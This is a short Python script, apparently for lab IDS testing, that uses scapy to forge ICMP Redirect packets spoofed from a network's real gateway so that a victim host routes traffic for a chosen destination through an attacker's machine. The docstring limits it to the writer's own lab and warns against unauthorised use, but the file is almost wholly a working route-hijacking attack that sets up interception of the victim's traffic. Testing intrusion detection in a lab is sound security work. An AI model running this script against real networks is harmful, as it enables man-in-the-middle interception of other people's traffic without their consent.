"""LAB ONLY: send a forged ICMP Redirect to test the IDS.

Run from the Kali attacker VM against YOUR OWN lab victim. Never use this on a
network you do not own or have written permission to test.

    sudo python3 icmp_redirect_attack.py --victim 192.168.56.20 \
        --gateway 192.168.56.2 --attacker 192.168.56.66 --target 8.8.8.8
"""
import argparse

from scapy.all import ICMP, IP, UDP, send

p = argparse.ArgumentParser()
p.add_argument("--victim", required=True, help="victim IP")
p.add_argument("--gateway", required=True, help="real gateway IP (the redirect is spoofed as coming from it)")
p.add_argument("--attacker", required=True, help="new 'gateway' the victim should use (attacker IP)")
p.add_argument("--target", default="8.8.8.8", help="destination whose route we hijack")
p.add_argument("--count", type=int, default=5)
a = p.parse_args()

# The ICMP redirect carries the IP header of the "original" packet (victim -> target).
pkt = (IP(src=a.gateway, dst=a.victim) /
       ICMP(type=5, code=1, gw=a.attacker) /
       IP(src=a.victim, dst=a.target) / UDP(sport=53, dport=53))
send(pkt, count=a.count, inter=0.5, verbose=True)
print(f"[+] Sent {a.count} ICMP redirects: {a.victim} -> route {a.target} via {a.attacker}")
